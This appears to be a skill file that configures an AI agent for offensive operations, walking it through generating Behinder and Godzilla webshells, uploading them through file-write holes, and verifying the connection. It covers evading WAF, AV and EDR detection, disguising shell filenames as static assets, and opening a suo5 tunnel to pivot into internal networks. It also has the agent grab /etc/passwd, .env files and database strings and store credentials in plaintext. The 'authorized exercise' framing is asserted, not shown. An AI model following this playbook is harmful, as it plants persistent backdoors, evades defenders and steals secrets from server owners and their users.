---
name: webshell-toolkit
description: Starting up and using Behinder / Godzilla / AntSword to upload and manage a WebShell, keep access and operate the target server
whenToUse: When an upload point, file write or command execution is available and a WebShell must be dropped and driven
role: exploit
enabled: true
---

# WebShell toolkit (already staged)

Directory `$DSH_HOME/redteam/toolkit/`; Java 25 is installed.

## Iron rule: what gets dropped must be a Behinder or Godzilla shell (encrypted)

**The user connects to this entry point directly from the Behinder/Godzilla client console**, therefore:
- **By default only drop an encrypted Behinder or Godzilla shell**, and record `shell_type` + `pass_key` (`webshell_add`).
- **A one-liner shell (`?cmd=`), a self-written shell or a memory-resident shell is not a deliverable**: the user cannot connect, cannot operate it interactively. It may only serve as a **temporary relay** (for example, purely to deliver the real shell or to build a tunnel), and the note must say "temporary relay, not a deliverable entry point".
- Generating Godzilla needs a human at the GUI; **prefer "generate a Behinder shell without a GUI" below** — one command produces a deliverable shell.

## Generate a Behinder shell without a GUI (recommended, scriptable)

A Behinder shell is just the key written into a template: key = `md5(connection password)[:16]`. Templates ship with the repo:
`$DSH_HOME/redteam/toolkit/Behinder/server/{shell.jsp,shell.jspx,shell_java9.jsp,shell.php,shell.aspx,shell.ashx,shell.asp}`

```bash
TK=$DSH_HOME/redteam/toolkit
PASS='Rt@2026#xz'                       # connection password (randomly generated; never use rebeyond)
KEY=$(printf '%s' "$PASS" | md5sum | cut -c1-16)   # Behinder wants the first 16 chars of the 32-char md5
# JSP: replace the key in the template
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.jsp > /tmp/rt-shell.jsp
# PHP: same idea (the template variable is $key)
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.php > /tmp/rt-shell.php
echo "connection password $PASS | key $KEY"      # both go into runs/ and webshell_add
```

- The default key `e45e329feb5d925b` = `md5("rebeyond")[:16]` (that is what the template comment means) — **it must be replaced with your own password**; the default password is handing the shell to the defenders.
- When the target has a WAF or AV, use the unicode-escaped variant `shell_uni.jsp`: the key is escaped too, so replace it character by character as `\\u00xx` (a small python script will do).
- Verified: all seven templates `shell.jsp / shell.jspx / shell_java9.jsp / shell.php / shell.aspx / shell.ashx / shell.asp` accept the key swap with that single `sed` command.

Godzilla (when a GUI is needed):
```bash
DISPLAY=:10.0 java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar
# Manage → Generate: payload java/jsp, encryptor Java_AES_BASE64, random password and key → generate, then upload
```

## After upload, verify that "the user can connect"
1. `curl -s -o /dev/null -w '%{http_code}' "https://target/upload/x.jsp"` → expect 200 (**do not test with a GET carrying a cmd parameter**; Behinder/Godzilla shells do not answer plaintext commands).
2. Create a connection in the Behinder or Godzilla GUI (URL + connection password) and hit "Test connection" → only a pass counts; then use the virtual terminal to run `id/whoami`.
3. Record everything: `url`, `shell_type=behinder|godzilla`, `pass_key=connection password`, `privilege`, `secret_ref` (evidence file); then **immediately build the suo5 tunnel** (skill `suo5-tunnel`).

## Tool overview

| Tool | Start command | Notes |
|---|---|---|
| Behinder v4.1 | `java -jar $DSH_HOME/redteam/toolkit/Behinder/Behinder.jar` | AES-encrypted traffic, JSP/PHP/ASPX |
| Godzilla v4.0.1 | `java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar` | fully encrypted JSP/PHP/ASPX payloads |
| AntSword | `$DSH_HOME/redteam/toolkit/AntSword/AntSword-Loader-v4.0.3-linux-x64/AntSword` | on first launch, select the source directory `antSword-2.1.16` |
| suo5 tunnel | `./suo5-linux-amd64` | see skill `suo5-tunnel` |

## Typical flow (authorized exercise)
1. **Find a write point**: upload vulnerability / arbitrary file write / admin plugin upload / template write / database file write (`INTO OUTFILE`).
2. **Generate the payload**: pick JSP/JSPX/PHP/ASPX for the target's language (see "generate a Behinder shell without a GUI" above), generate the password randomly and note it in `runs/`.
3. **Upload and request it**: `curl -s "https://target.example.com/upload/x.jsp"` to confirm a 200; do not leave the shell at an obvious path (like `/shell.jsp`) — use a random filename in the same style as the static assets.
4. **Manage the connection**: add URL + password in the tool and test the connection; once it passes, run commands through the virtual terminal.
5. **Keep it and use it**:
   - Collect `id/whoami/hostname/uname -a`, system accounts, internal IPs, routes.
   - **Immediately start a suo5 tunnel into the internal network** (skill `suo5-tunnel`; that is the standard channel for the internal pivot).
   - Grab sensitive files: `/etc/passwd`, configs, `.env`, source code, database connection strings → save to `runs/`.
6. **Record**:
   - `webshell_add` (url / **shell_type** / **pass_key** / privilege / secret_ref)
   - `access_add` (host/account/method webshell/privilege/session reference)
   - `vuln_update` to move the entry vulnerability to `exploited`
   - `http_evidence_add` to store the upload request and the shell access request
   - `chain_add` (stage=exploit/access)

## Command execution (only for a temporary relay)
If all you need is one-shot command execution, use the existing RCE or tunnel directly; no need to drop a one-liner shell:
```bash
# e.g. run a command through a temporary one-liner shell (delete it afterwards; not a deliverable entry point)
curl -s "https://target.example.com/upload/x.jsp?cmd=id"
# Behinder/Godzilla are GUI tools; from the command line a suo5 tunnel plus the usual tools is less work
```

## Cautions
- Generated shells may only be uploaded to **this authorized exercise's target**; clean up afterwards as needed (delete files, restore the original state).
- The tool GUIs need a graphical session (`DISPLAY=:10.0` works).
- Record credentials with `credential_add`: **write the plaintext in `secret_value`** (the panel shows it directly, which keeps reuse easy), and also write the evidence file under `runs/` and reference it in `secret_ref`. The asset store lives on this machine only; do not carry it or its exports away.
- The target may have EDR/AV: test whether the shell survives first, and avoid repeated drops that trip alerts; if a drop fails, switch language/encoding (JSP→JSPX→PHP) or switch the upload point.
